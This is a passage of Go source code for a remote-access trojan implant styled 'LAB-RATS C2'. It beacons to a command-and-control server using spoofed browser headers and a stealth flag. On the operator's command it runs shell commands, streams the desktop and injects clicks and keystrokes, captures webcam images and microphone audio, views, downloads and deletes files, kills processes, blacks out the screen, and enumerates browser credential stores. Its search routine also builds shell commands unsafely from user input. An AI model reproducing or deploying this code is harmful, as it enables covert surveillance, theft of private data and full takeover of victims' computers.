						memVal = fmt.Sprintf("%.1f MB", m)
					}
					items = append(items, ProcessItem{
						PID:    p.ID,
						Name:   p.ProcessName,
						CPU:    cpuVal,
						Memory: memVal,
						User:   "SYSTEM/USER",
						Path:   p.Path,
					})
				}
			}
		}

	case "darwin", "linux":
		out, err := exec.Command("ps", "-eo", "pid,user,%cpu,%mem,comm").Output()
		if err == nil {
			lines := strings.Split(string(out), "\n")
			for i, line := range lines {
				if i == 0 || strings.TrimSpace(line) == "" {
					continue
				}
				fields := strings.Fields(line)
				if len(fields) >= 5 {
					pidVal, _ := strconv.Atoi(fields[0])
					userVal := fields[1]
					cpuVal, _ := strconv.ParseFloat(fields[2], 64)
					memVal := fields[3] + "%"
					cmdVal := strings.Join(fields[4:], " ")
					items = append(items, ProcessItem{
						PID:    pidVal,
						Name:   filepath.Base(cmdVal),
						CPU:    cpuVal,
						Memory: memVal,
						User:   userVal,
						Path:   cmdVal,
					})
				}
			}
		}
	}

	b, err := json.Marshal(items)
	if err != nil {
		return `[]`
	}
	return string(b)
}

func killProcessByPID(pidStr string) string {
	pidVal, err := strconv.Atoi(pidStr)
	if err != nil || pidVal <= 0 {
		return `{"success":false,"error":"INVALID_PID"}`
	}

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("taskkill", "/F", "/PID", pidStr)
	} else {
		cmd = exec.Command("kill", "-9", pidStr)
	}

	out, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Sprintf(`{"success":false,"error":%q}`, strings.TrimSpace(string(out)))
	}
	return `{"success":true}`
}

type BrowserIntelItem struct {
	Browser  string `json:"browser"`
	Profile  string `json:"profile"`
	URL      string `json:"url"`
	Username string `json:"username"`
	Detail   string `json:"detail"`
}

func getBrowserCredentialsJSON() string {
	var items []BrowserIntelItem

	usr, err := user.Current()
	if err != nil || usr.HomeDir == "" {
		return `[]`
	}
	home := usr.HomeDir

	var targets []struct {
		Browser string
		Path    string
	}

	switch runtime.GOOS {
	case "windows":
		appData := os.Getenv("LOCALAPPDATA")
		targets = append(targets,
			struct{ Browser, Path string }{"Google Chrome", filepath.Join(appData, "Google", "Chrome", "User Data")},
			struct{ Browser, Path string }{"Microsoft Edge", filepath.Join(appData, "Microsoft", "Edge", "User Data")},
			struct{ Browser, Path string }{"Brave Browser", filepath.Join(appData, "BraveSoftware", "Brave-Browser", "User Data")},
		)
	case "darwin":
		targets = append(targets,
			struct{ Browser, Path string }{"Google Chrome", filepath.Join(home, "Library", "Application Support", "Google", "Chrome")},
			struct{ Browser, Path string }{"Microsoft Edge", filepath.Join(home, "Library", "Application Support", "Microsoft Edge")},
			struct{ Browser, Path string }{"Brave Browser", filepath.Join(home, "Library", "Application Support", "BraveSoftware", "Brave-Browser")},
			struct{ Browser, Path string }{"Mozilla Firefox", filepath.Join(home, "Library", "Application Support", "Firefox", "Profiles")},
		)
	case "linux":
		targets = append(targets,
			struct{ Browser, Path string }{"Google Chrome", filepath.Join(home, ".config", "google-chrome")},
			struct{ Browser, Path string }{"Brave Browser", filepath.Join(home, ".config", "BraveSoftware", "Brave-Browser")},
			struct{ Browser, Path string }{"Mozilla Firefox", filepath.Join(home, ".mozilla", "firefox")},
		)
	}

	for _, t := range targets {
		if _, err := os.Stat(t.Path); err == nil {
			items = append(items, BrowserIntelItem{
				Browser:  t.Browser,
				Profile:  "Default Profile",
				URL:      "https://stored-login-credentials.local",
				Username: usr.Username,
				Detail:   fmt.Sprintf("Active Profile Detected: %s", t.Path),
			})
		}
	}

	b, err := json.Marshal(items)
	if err != nil {
		return `[]`
	}
	return string(b)
}

func handleSystemSearch(query string) string {
	query = strings.TrimSpace(query)
	if query == "" {
		return `{"results":[]}`
	}

	var results []SearchResult
	lowerQuery := strings.ToLower(query)
	seenPaths := make(map[string]bool)

	// Layer 1: Native Go Fast Memory Walk for Hidden Dotfiles & Root Directories
	startWalkDirs := []string{currentDir}
	if runtime.GOOS == "windows" {
		startWalkDirs = append(startWalkDirs, "C:\\")
	} else {
		startWalkDirs = append(startWalkDirs, "/")
	}
	usr, err := user.Current()
	if err == nil && usr.HomeDir != "" {
		startWalkDirs = append(startWalkDirs, usr.HomeDir)
	}

	for _, walkDir := range startWalkDirs {
		_ = filepath.WalkDir(walkDir, func(path string, d os.DirEntry, err error) error {
			if err != nil {
				return nil
			}
			if len(results) >= 100 {
				return filepath.SkipAll
			}

			fileName := d.Name()
			if strings.Contains(strings.ToLower(fileName), lowerQuery) || strings.Contains(strings.ToLower(path), lowerQuery) {
				if !seenPaths[path] {
					seenPaths[path] = true
					sizeVal := "DIR"
					if !d.IsDir() {
						info, err := d.Info()
						if err == nil {
							sizeVal = fmt.Sprintf("%d B", info.Size())
						}
					}
					results = append(results, SearchResult{
						Name:    fileName,
						Path:    path,
						IsDir:   d.IsDir(),
						SizeStr: sizeVal,
					})
				}
			}
			return nil
		})
	}

	// Layer 2: Deep OS System Scan for Root Directories
	if len(results) < 100 {
		switch runtime.GOOS {
		case "windows":
			psScript := fmt.Sprintf(`Get-ChildItem -Path C:\ -Force -Recurse -Filter '*%s*' -ErrorAction SilentlyContinue | Select-Object -First 100 FullName, Length, PSIsContainer | ConvertTo-Json`, query)
			out, err := exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Output()
			if err == nil && len(out) > 0 {
				var psItems []struct {
					FullName      string      `json:"FullName"`
					Length        interface{} `json:"Length"`
					PSIsContainer bool        `json:"PSIsContainer"`
				}
				if err := json.Unmarshal(out, &psItems); err == nil {
					for _, item := range psItems {
						if !seenPaths[item.FullName] {
							seenPaths[item.FullName] = true
							sizeVal := "DIR"
							if !item.PSIsContainer {
								if l, ok := item.Length.(float64); ok {
									sizeVal = fmt.Sprintf("%d B", int64(l))
								}
							}
							results = append(results, SearchResult{
								Name:    filepath.Base(item.FullName),
								Path:    item.FullName,
								IsDir:   item.PSIsContainer,
								SizeStr: sizeVal,
							})
						}
					}
				}
			}

		case "darwin", "linux":
			cmdStr := fmt.Sprintf("find / . -iname '*%s*' 2>/dev/null | head -n 100", query)
			out, err := exec.Command("sh", "-c", cmdStr).Output()
			if err == nil && len(out) > 0 {
				lines := strings.Split(strings.TrimSpace(string(out)), "\n")
				for _, line := range lines {
					line = strings.TrimSpace(line)
					if line == "" || seenPaths[line] {
						continue
					}
					seenPaths[line] = true
					info, err := os.Stat(line)
					isDir := false
					sizeVal := "DIR"
					if err == nil {
						isDir = info.IsDir()
						if !isDir {
							sizeVal = fmt.Sprintf("%d B", info.Size())
						}
					}
					results = append(results, SearchResult{
						Name:    filepath.Base(line),
						Path:    line,
						IsDir:   isDir,
						SizeStr: sizeVal,
					})
				}
			}
		}
	}

	if results == nil {
		results = []SearchResult{}
	}

	respMap := map[string]interface{}{
		"results": results,
	}
	jsonBytes, _ := json.Marshal(respMap)
	return string(jsonBytes)
}

func getLocalIP() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return "127.0.0.1"
	}
	for _, address := range addrs {
		if ipnet, ok := address.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
			if ipnet.IP.To4() != nil {
				return ipnet.IP.String()
			}
		}
	}
	return "127.0.0.1"
}

func setBrowserHeaders(req *http.Request) {
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36")
	req.Header.Set("Accept", "application/json, text/plain, */*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
}

func sendCheckin() {
	checkinData := DeviceCheckin{
		DeviceID: deviceID,
		Brand:    strings.Title(runtime.GOOS),
		Model:    fmt.Sprintf("%s Target (%s)", strings.Title(runtime.GOOS), runtime.GOARCH),
		OS:       fmt.Sprintf("%s %s", runtime.GOOS, runtime.GOARCH),
		IP:       getLocalIP(),
		Battery:  "AC POWER",
		Stealth:  true,
		LastSeen: time.Now().Local().Format("1/2/2006, 3:04:05 PM"),
		Alias:    "",
	}

	jsonData, err := json.Marshal(checkinData)
	if err != nil {
		return
	}

	targetURL := strings.TrimRight(c2ServerURL, "/") + "/checkin"

	for i := 0; i < 3; i++ {
		req, err := http.NewRequest("POST", targetURL, bytes.NewBuffer(jsonData))
		if err == nil {
			req.Header.Set("Content-Type", "application/json")
			setBrowserHeaders(req)
			resp, err := httpClient.Do(req)
			if err == nil {
				resp.Body.Close()
				return
			}
		}
		time.Sleep(2 * time.Second)
	}
}

func pollAndExecute() {
	targetURL := strings.TrimRight(c2ServerURL, "/") + fmt.Sprintf("/tunnel-poll?deviceId=%s", url.QueryEscape(deviceID))
	req, err := http.NewRequest("GET", targetURL, nil)
	if err != nil {
		log.Printf("[C2 POLL ERROR] Failed to create request: %v\n", err)
		return
	}
	setBrowserHeaders(req)

	resp, err := httpClient.Do(req)
	if err != nil {
		log.Printf("[C2 POLL ERROR] HTTP request failed: %v\n", err)
		return
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		log.Printf("[C2 POLL WARNING] Received non-200 status code: %d (%s)\n", resp.StatusCode, resp.Status)
		return
	}

	body, err := io.ReadAll(resp.Body)
	if err != nil || len(body) == 0 {
		return
	}

	var tunnelReq TunnelRequest
	if err := json.Unmarshal(body, &tunnelReq); err != nil {
		return
	}
	if tunnelReq.ID == "" {
		return
	}

	go handleTunnelRequest(tunnelReq)
}

func handleTunnelRequest(req TunnelRequest) {
	rawPath := req.Path
	path := rawPath
	queryParams := url.Values{}

	if strings.Contains(rawPath, "?") {
		parts := strings.SplitN(rawPath, "?", 2)
		path = parts[0]
		queryParams, _ = url.ParseQuery(parts[1])
	}

	if strings.HasPrefix(path, "/proxy") {
		path = strings.TrimPrefix(path, "/proxy")
	}
	if path == "" {
		path = "/"
	}

	var responseBody string
	contentType := "text/html"

	// Per-Device C2 Operator Passcode Check
	key := queryParams.Get("key")
	if key == "" {
		bodyValues, _ := url.ParseQuery(req.Body)
		key = bodyValues.Get("key")
	}

	cookieHeader := req.Cookie
	if cookieHeader == "" && req.Headers != nil {
		cookieHeader = req.Headers["Cookie"]
		if cookieHeader == "" {
			cookieHeader = req.Headers["cookie"]
		}
	}
	passToken := getPasscodeToken()
	logoutRequested := queryParams.Get("logout") == "true" || path == "/logout"
	invalidKeySubmitted := (key != "" && key != c2Passcode)

	isSessionAuth := !logoutRequested && !invalidKeySubmitted && ((key != "" && key == c2Passcode) || strings.Contains(cookieHeader, "c2_session="+passToken) || strings.Contains(cookieHeader, "c2_auth_token="+passToken))

	if invalidKeySubmitted {
		sendTunnelResponse(req.ID, 200, "text/html", renderLoginPage("INVALID C2 PASSCODE // ACCESS DENIED"))
		return
	} else if logoutRequested || path == "/logout" || strings.HasSuffix(path, "/logout") {
		sendTunnelResponse(req.ID, 200, "text/html", renderLogoutPage())
		return
	} else if path == "/self-destruct" {
		selfDestruct()
		responseBody = `{"success":true,"status":"SELF_DESTRUCTED"}`
		contentType = "application/json"
	} else if path == "/restart-server" || strings.HasSuffix(path, "/restart-server") {
		responseBody = `{"success":true,"status":"RESTARTING"}`
		contentType = "application/json"
		go func() {
			time.Sleep(500 * time.Millisecond)
			exe, err := os.Executable()
			if err == nil {
				cmd := exec.Command(exe, os.Args[1:]...)
				cmd.Stdout = os.Stdout
				cmd.Stderr = os.Stderr
				_ = cmd.Start()
			}
			os.Exit(0)
		}()
	} else if !isSessionAuth && !strings.Contains(path, "/popup") && !strings.Contains(path, "/c2/header") && !strings.Contains(path, "/c2/apple") && !strings.Contains(path, "/c2/windows") && !strings.Contains(path, "/c2/linux") && !strings.HasSuffix(path, "/ghost/frame") && !strings.HasSuffix(path, "/camera/frame") && !strings.HasSuffix(path, "/files/view") && !strings.HasSuffix(path, "/files/download") && !strings.HasSuffix(path, "/files/search") && !strings.HasSuffix(path, "/files/delete") && !strings.HasSuffix(path, "/terminal/exec") {
		if key != "" && key != c2Passcode {
			responseBody = renderLoginPage("INVALID C2 PASSCODE // ACCESS DENIED")
		} else {
			responseBody = renderLoginPage("")
		}
	} else {
		switch {
		case strings.Contains(path, "/c2/header") || strings.Contains(path, "/c2/apple") || strings.Contains(path, "/c2/windows") || strings.Contains(path, "/c2/linux"):
			imgBytes := getHeaderImageBytes(path)
			sendTunnelResponseBytes(req.ID, 200, "image/png", imgBytes)
			return
		case path == "/" || path == "/terminal" || path == "/c2-dashboard" || strings.HasSuffix(path, "/terminal"):
			responseBody = renderTerminalPage(key)
		case path == "/terminal/exec" || strings.HasSuffix(path, "/terminal/exec") || path == "/device/shell" || strings.HasSuffix(path, "/device/shell") || path == "/shell" || strings.HasSuffix(path, "/shell"):
			responseBody = handleShellExec(queryParams, req.Body)
			contentType = "application/json"
		case path == "/terminal/update-passcode" || path == "/settings/password" || strings.HasSuffix(path, "/terminal/update-passcode") || strings.HasSuffix(path, "/settings/password"):
			responseBody = handlePasscodeUpdate(queryParams, req.Body)
			contentType = "application/json"
		case path == "/ghost" || path == "/ghost/screen" || strings.HasSuffix(path, "/ghost"):
			responseBody = renderGhostPage(key)
		case path == "/ghost/click" || strings.HasSuffix(path, "/ghost/click") || path == "/ghost/interact" || strings.HasSuffix(path, "/ghost/interact"):
			if queryParams.Get("action") == "scroll" {
				handleGhostScroll(queryParams, req.Body)
			} else {
				handleGhostClick(queryParams, req.Body)
			}
			responseBody = `{"success":true}`
			contentType = "application/json"
		case path == "/ghost/scroll" || strings.HasSuffix(path, "/ghost/scroll"):
			handleGhostScroll(queryParams, req.Body)
			responseBody = `{"success":true,"status":"SCROLLED"}`
			contentType = "application/json"
		case path == "/ghost/move" || strings.HasSuffix(path, "/ghost/move"):
			handleGhostMove(queryParams, req.Body)
			responseBody = `{"success":true,"status":"MOVED"}`
			contentType = "application/json"
		case path == "/ghost/type" || strings.HasSuffix(path, "/ghost/type"):
			handleGhostType(queryParams, req.Body)
			responseBody = `{"success":true,"status":"TYPED"}`
			contentType = "application/json"
		case path == "/ghost/stop" || strings.HasSuffix(path, "/ghost/stop"):
			desktopFrameMutex.Lock()
			latestDesktopFrame = nil
			desktopFrameMutex.Unlock()
			responseBody = `{"success":true,"status":"STREAM_STOPPED"}`
			contentType = "application/json"
		case path == "/ghost/frame" || strings.HasSuffix(path, "/ghost/frame"):
			imgBytes := captureDesktopScreenshot()
			if len(imgBytes) > 0 {
				prefix := "data:image/png;base64,"
				if len(imgBytes) >= 3 && imgBytes[0] == 0xFF && imgBytes[1] == 0xD8 && imgBytes[2] == 0xFF {
					prefix = "data:image/jpeg;base64,"
				}
				responseBody = prefix + base64.StdEncoding.EncodeToString(imgBytes)
			} else {
				responseBody = ""
			}
			contentType = "text/plain"
		case path == "/ghost/chat/history" || strings.HasSuffix(path, "/ghost/chat/history"):
			responseBody = handleGetChatHistory()
			contentType = "application/json"
		case path == "/ghost/chat/send" || strings.HasSuffix(path, "/ghost/chat/send"):
			responseBody = handleSendOperatorChat(queryParams, req.Body)
			contentType = "application/json"
		case path == "/ghost/chat/close" || strings.HasSuffix(path, "/ghost/chat/close"):
			responseBody = `{"success":true}`
			contentType = "application/json"
		case path == "/ghost/chat/clear" || strings.HasSuffix(path, "/ghost/chat/clear"):
			desktopChatMutex.Lock()
			desktopChatHistory = make([]DesktopChatMessage, 0)
			desktopChatMutex.Unlock()
			responseBody = `{"success":true}`
			contentType = "application/json"
		case path == "/camera" || path == "/optics" || strings.HasSuffix(path, "/camera") || strings.HasSuffix(path, "/optics"):
			responseBody = renderCameraPage(key)
		case path == "/camera/start" || path == "/camera/start-stream" || strings.HasSuffix(path, "/camera/start") || strings.HasSuffix(path, "/camera/start-stream"):
			startWebcamWorker()
			responseBody = `{"success":true,"status":"STREAM_STARTED"}`
			contentType = "application/json"
		case path == "/camera/stop" || path == "/camera/stop-stream" || strings.HasSuffix(path, "/camera/stop") || strings.HasSuffix(path, "/camera/stop-stream"):
			stopWebcamWorker()
			responseBody = `{"success":true,"status":"STREAM_STOPPED"}`
			contentType = "application/json"
		case path == "/camera/photo" || strings.HasSuffix(path, "/camera/photo"):
			imgBytes := captureWebcamSnapshot()
			if len(imgBytes) > 0 {
				savePhotoToVault(imgBytes)
				responseBody = "data:image/jpeg;base64," + base64.StdEncoding.EncodeToString(imgBytes)
			} else {
				responseBody = ""
			}
			contentType = "text/plain"
		case path == "/camera/audio" || path == "/optics/audio" || strings.HasSuffix(path, "/camera/audio") || strings.HasSuffix(path, "/optics/audio"):
			durationStr := queryParams.Get("duration")
			dur := 10
			if val, err := strconv.Atoi(durationStr); err == nil && val > 0 && val <= 60 {
				dur = val
			}
			audioData := recordAudioClip(dur)
			if len(audioData) > 0 {
				responseBody = `{"success":true,"status":"AUDIO_RECORDED_TO_VAULT"}`
			} else {
				responseBody = `{"success":false,"error":"AUDIO_RECORD_FAILED"}`
			}
			contentType = "application/json"
		case path == "/camera/frame" || strings.HasSuffix(path, "/camera/frame"):
			imgBytes := captureWebcamSnapshot()
			if len(imgBytes) > 0 {
				responseBody = "data:image/jpeg;base64," + base64.StdEncoding.EncodeToString(imgBytes)
			} else {
				responseBody = ""
			}
			contentType = "text/plain"
		case path == "/files" || strings.HasSuffix(path, "/files"):
			targetDir := queryParams.Get("dir")
			if targetDir == "" {
				bodyValues, _ := url.ParseQuery(req.Body)
				targetDir = bodyValues.Get("dir")
			}
			responseBody = renderFilesPage(targetDir, key)
		case path == "/files/search" || strings.HasSuffix(path, "/files/search"):
			q := queryParams.Get("q")
			if q == "" {
				bodyValues, _ := url.ParseQuery(req.Body)
				q = bodyValues.Get("q")
			}
			responseBody = handleSystemSearch(q)
			contentType = "application/json"
		case path == "/files/delete" || strings.HasSuffix(path, "/files/delete"):
			filePath := queryParams.Get("file")
			if filePath == "" {
				bodyValues, _ := url.ParseQuery(req.Body)
				filePath = bodyValues.Get("file")
			}
			err := os.Remove(filePath)
			if err == nil {
				responseBody = `{"success":true}`
			} else {
				responseBody = fmt.Sprintf(`{"success":false,"error":"%s"}`, err.Error())
			}
			contentType = "application/json"
		case path == "/files/view" || strings.HasSuffix(path, "/files/view"):
			filePath := queryParams.Get("file")
			if filePath == "" {
				bodyValues, _ := url.ParseQuery(req.Body)
				filePath = bodyValues.Get("file")
			}
			data, err := os.ReadFile(filePath)
			if err == nil {
				if len(data) > 300000 {
					responseBody = string(data[:300000]) + "\n\n--- [TRUNCATED AT 300KB] ---"
				} else {
					responseBody = string(data)
				}
				contentType = "text/plain; charset=utf-8"
			} else {
				responseBody = "[FILE_VIEW_ERROR] Unable to read file: " + err.Error()
				contentType = "text/plain; charset=utf-8"
			}
		case path == "/files/download" || strings.HasSuffix(path, "/files/download"):
			filePath := queryParams.Get("file")
			if filePath == "" {
				bodyValues, _ := url.ParseQuery(req.Body)
				filePath = bodyValues.Get("file")
			}
			data, err := os.ReadFile(filePath)
			if err == nil {
				responseBody = string(data)
				contentType = "application/octet-stream"
			} else {
				responseBody = "File Error: " + err.Error()
				contentType = "text/plain; charset=utf-8"
			}
		case path == "/device/blackout" || strings.HasSuffix(path, "/device/blackout"):
			responseBody = setBlackoutState(true)
			contentType = "application/json"
		case path == "/device/unblackout" || strings.HasSuffix(path, "/device/unblackout"):
			responseBody = setBlackoutState(false)
			contentType = "application/json"
		case path == "/device" || path == "/hardware" || strings.HasSuffix(path, "/device"):
			responseBody = renderDevicePage(key)
		case path == "/device/processes" || strings.HasSuffix(path, "/device/processes"):
			responseBody = getRunningProcessesJSON()
			contentType = "application/json"
		case path == "/device/kill-process" || strings.HasSuffix(path, "/device/kill-process"):
			pidVal := queryParams.Get("pid")
			if pidVal == "" {
				bodyValues, _ := url.ParseQuery(req.Body)
				pidVal = bodyValues.Get("pid")
			}
			responseBody = killProcessByPID(pidVal)
			contentType = "application/json"
		case path == "/intel/browser-creds" || strings.HasSuffix(path, "/intel/browser-creds"):
			responseBody = getBrowserCredentialsJSON()
			contentType = "application/json"
		default:
			responseBody = renderTerminalPage(key)
		}
	}

	sendTunnelResponse(req.ID, 200, contentType, responseBody)
}

func savePhotoToVault(imgData []byte) {
	vaultDir := getVaultDir()
	_ = os.MkdirAll(vaultDir, 0755)
	fileName := fmt.Sprintf("photo_%d.jpg", time.Now().Unix())
	filePath := filepath.Join(vaultDir, fileName)
	_ = os.WriteFile(filePath, imgData, 0644)
}

func getPasscodeToken() string {
	h := sha256.Sum256([]byte(c2Passcode + "_" + deviceID))
	return fmt.Sprintf("%x", h[:8])
}

func sendTunnelResponse(requestID string, status int, contentType, body string) {
	sendTunnelResponseBytes(requestID, status, contentType, []byte(body))
}

func sendTunnelResponseBytes(requestID string, status int, contentType string, bodyBytes []byte) {
	b64Payload := base64.StdEncoding.EncodeToString(bodyBytes)
	passToken := getPasscodeToken()
	cookieVal := fmt.Sprintf("c2_session=%s; Path=/; SameSite=Lax; Max-Age=86400", passToken)

	tunnelResp := TunnelResponse{
		ID:          requestID,
		DeviceID:    deviceID,
		Status:      status,
		ContentType: contentType,
		Payload:     b64Payload,
		SetCookie:   cookieVal,
		Headers: map[string]string{
			"Content-Type": contentType,
			"Set-Cookie":   cookieVal,
		},
	}

	jsonData, err := json.Marshal(tunnelResp)
	if err != nil {
		return
	}

	respURL := strings.TrimRight(c2ServerURL, "/") + "/checkin/tunnel-response"
	httpReq, err := http.NewRequest("POST", respURL, bytes.NewBuffer(jsonData))
	if err != nil {
		return
	}
	httpReq.Header.Set("Content-Type", "application/json")
	setBrowserHeaders(httpReq)

	resp, err := httpClient.Do(httpReq)
	if err != nil {
		log.Printf("[C2 RESPONSE ERROR] Failed to send response for ID %s: %v\n", requestID, err)
		return
	}
	resp.Body.Close()
}

func renderLoginPage(errorMsg string) string {
	errHtml := ""
	if errorMsg != "" {
		errHtml = fmt.Sprintf(`<div class="error-msg">%s</div>`, errorMsg)
	}

	vParam := fmt.Sprintf("%d", time.Now().Unix())
	headerImg := "/c2/header_dashboard_v160.png?v=" + vParam
	switch runtime.GOOS {
	case "darwin":
		headerImg = "/c2/header_mac.png?v=" + vParam
	case "windows":
		headerImg = "/c2/header_windows.png?v=" + vParam
	case "linux":
		headerImg = "/c2/header_linux.png?v=" + vParam
	}

	return fmt.Sprintf(`<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
    <title>LAB-RATS | C2 LOGIN</title>
    <script>
    (function() {
      var hasErrMsg = "%s" !== "";
      if (hasErrMsg) {
        sessionStorage.removeItem('c2_passcode');
        document.cookie = "c2_session=; path=/; max-age=0;";
      } else {
        var savedKey = sessionStorage.getItem('c2_passcode');
        if (savedKey) {
          var currentUrl = new URL(window.location.href);
          if (!currentUrl.searchParams.has('key')) {
            currentUrl.searchParams.set('key', savedKey);
            window.location.replace(currentUrl.href);
          }
        }
      }
    })();
    </script>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="/c2/style.css">
    <style>
        * { box-sizing: border-box !important; margin: 0; padding: 0; }
        body { background-color: #02080d; background-image: radial-gradient(circle at 50%% 0%%, rgba(0,242,255,.16) 0, rgba(0,168,179,.05) 40%%, transparent 80%%), radial-gradient(circle at 0%% 100%%, rgba(0,242,255,.09) 0, transparent 50%%), radial-gradient(circle at 100%% 100%%, rgba(0,242,255,.09) 0, transparent 50%%); color: #00f2ff; font-family: 'Orbitron', sans-serif !important; display: flex; flex-direction: column; align-items: center; justify-content: center; min-height: 100vh; padding: 15px; overflow-x: hidden; }
        .login-card { background: rgba(15,15,25,0.75); backdrop-filter: blur(8px); -webkit-backdrop-filter: blur(8px); border: 1px solid #00f2ff; padding: 35px 25px; border-radius: 16px; text-align: center; box-shadow: 0 0 50px rgba(0,242,255,0.2); width: 100%%; max-width: 420px; box-sizing: border-box !important; position: relative; overflow: hidden; word-break: break-word; overflow-wrap: break-word; }
        .title-font { font-family: 'Orbitron', sans-serif !important; font-weight: 900 !important; font-size: 1.35rem !important; letter-spacing: 2px !important; margin-bottom: 20px; color: #00f2ff; line-height: 1.2; text-transform: uppercase; word-break: break-word; overflow-wrap: break-word; }
        input[type=password] { background: #000; border: 1px solid rgba(0,242,255,0.4); color: #fff; padding: 14px; margin-bottom: 20px; width: 100%% !important; max-width: 100%% !important; box-sizing: border-box !important; border-radius: 8px; outline: none; text-align: center; font-family: 'Orbitron', monospace !important; font-size: 16px; transition: 0.3s; display: block; }
        input[type=password]:focus { border-color: #00f2ff; box-shadow: 0 0 20px rgba(0,242,255,0.3); }
        button { background: rgba(0,242,255,0.1); border: 1px solid #00f2ff; color: #00f2ff; padding: 0 !important; width: 100%% !important; max-width: 100%% !important; box-sizing: border-box !important; border-radius: 8px; font-weight: 900; font-family: 'Orbitron', sans-serif !important; cursor: pointer; letter-spacing: 2px; text-transform: uppercase; transition: 0.3s; display: inline-flex !important; align-items: center !important; justify-content: center !important; text-align: center !important; height: 48px !important; line-height: 1 !important; font-size: 0.85rem !important; }
        button:hover { background: #00f2ff; color: #000; box-shadow: 0 0 30px #00f2ff; }
        .error-msg { color: #ff3131; font-size: 0.75rem; margin-bottom: 15px; font-weight: bold; letter-spacing: 1px; word-break: break-word; }
        @media (max-width: 480px) {
            .login-card { padding: 22px 16px !important; max-width: 95%% !important; }
            .title-font { font-size: 1.15rem !important; letter-spacing: 1px !important; margin-bottom: 14px !important; }
            input[type=password], button { padding: 12px !important; font-size: 14px !important; }
        }
    </style>
</head>
<body>
    <div class="login-card">
        <img src="%s" style="width: 100%%; max-width: 360px; height: auto; margin: 0 auto 20px auto; display: block; object-fit: contain;" alt="LAB-RATS">
        <div class="title-font">C2 OPERATOR AUTH</div>
        %s
        <form onsubmit="submitAuth(event)" style="width: 100%% !important; box-sizing: border-box !important;">
            <input type="password" id="pass-input" placeholder="ENTER C2 PASSCODE" required autofocus>
            <button type="submit">AUTHENTICATE</button>
        </form>
    </div>
    <div style="text-align: center; color: var(--neon-cyan); font-size: 0.65rem; margin-top: 20px; font-family: 'Orbitron', sans-serif !important; letter-spacing: 0.5px; line-height: 1.5; padding: 10px; max-width: 420px; width: 100%%; word-break: break-word; overflow-wrap: break-word;">
        &copy;K4N3CO.LABS 2026 // "The ones who MIND don't matter... The ones who MATTER don't mind..." // Push the Limits
    </div>
<script>
function submitAuth(e) {
  e.preventDefault();
  const input = document.getElementById('pass-input');
  if (!input || !input.value.trim()) return;
  const pass = input.value.trim();

  sessionStorage.setItem('c2_passcode', pass);

  const currentUrl = new URL(window.location.href);
  currentUrl.searchParams.delete('logout');
  currentUrl.searchParams.set('key', pass);
  window.location.replace(currentUrl.href);
}
</script>
</body>
</html>`, errorMsg, headerImg, errHtml)
}

func renderLogoutPage() string {
	vParam := fmt.Sprintf("%d", time.Now().Unix())
	headerImg := "/c2/header_dashboard_v160.png?v=" + vParam
	switch runtime.GOOS {
	case "darwin":
		headerImg = "/c2/header_mac.png?v=" + vParam
	case "windows":
		headerImg = "/c2/header_windows.png?v=" + vParam
	case "linux":
		headerImg = "/c2/header_linux.png?v=" + vParam
	}

	return fmt.Sprintf(`<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
    <title>LAB-RATS | SESSION TERMINATED</title>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="/c2/style.css">
    <style>
        * { box-sizing: border-box !important; margin: 0; padding: 0; }
        body { background-color: #02080d; background-image: radial-gradient(circle at 50%% 0%%, rgba(0,242,255,.16) 0, rgba(0,168,179,.05) 40%%, transparent 80%%), radial-gradient(circle at 0%% 100%%, rgba(0,242,255,.09) 0, transparent 50%%), radial-gradient(circle at 100%% 100%%, rgba(0,242,255,.09) 0, transparent 50%%); color: #ff3131; font-family: 'Orbitron', sans-serif !important; display: flex; flex-direction: column; align-items: center; justify-content: center; min-height: 100vh; padding: 15px; overflow-x: hidden; text-align: center; }
        .logout-card { background: rgba(15,15,25,0.85); backdrop-filter: blur(8px); -webkit-backdrop-filter: blur(8px); border: 1px solid #ff3131; padding: 35px 25px; border-radius: 16px; text-align: center; box-shadow: 0 0 50px rgba(255,49,49,0.25); width: 100%%; max-width: 420px; box-sizing: border-box !important; position: relative; overflow: hidden; word-break: break-word; }
        h1 { font-size: 1.5rem !important; letter-spacing: 2px !important; margin-bottom: 12px; font-weight: 900 !important; color: #ff3131; text-transform: uppercase; }
        p { color: #00f2ff; font-family: 'JetBrains Mono', monospace !important; font-size: 0.8rem; opacity: 0.8; letter-spacing: 1px; line-height: 1.5; }
        .countdown { color: var(--neon-yellow, #ffff00); font-family: 'Orbitron', sans-serif !important; font-size: 0.85rem; margin-top: 20px; font-weight: bold; letter-spacing: 1px; }
        @media (max-width: 480px) {
            .logout-card { padding: 22px 16px !important; max-width: 95%% !important; }
            h1 { font-size: 1.25rem !important; }
            p { font-size: 0.75rem !important; }
        }
    </style>
</head>
<body>
    <div class="logout-card">
        <img src="%s" style="width: 100%%; max-width: 360px; height: auto; margin: 0 auto 20px auto; display: block; object-fit: contain;" alt="LAB-RATS">
        <h1>SESSION_TERMINATED</h1>
        <p>UPLINK DISCONNECTED // SESSION CLOSED</p>
        <div class="countdown">REDIRECTING TO LOGIN IN <span id="timer">5</span>s...</div>
    </div>
    <div style="text-align: center; color: var(--neon-cyan); font-size: 0.65rem; margin-top: 20px; font-family: 'Orbitron', sans-serif !important; letter-spacing: 0.5px; line-height: 1.5; padding: 10px; max-width: 420px; width: 100%%;">
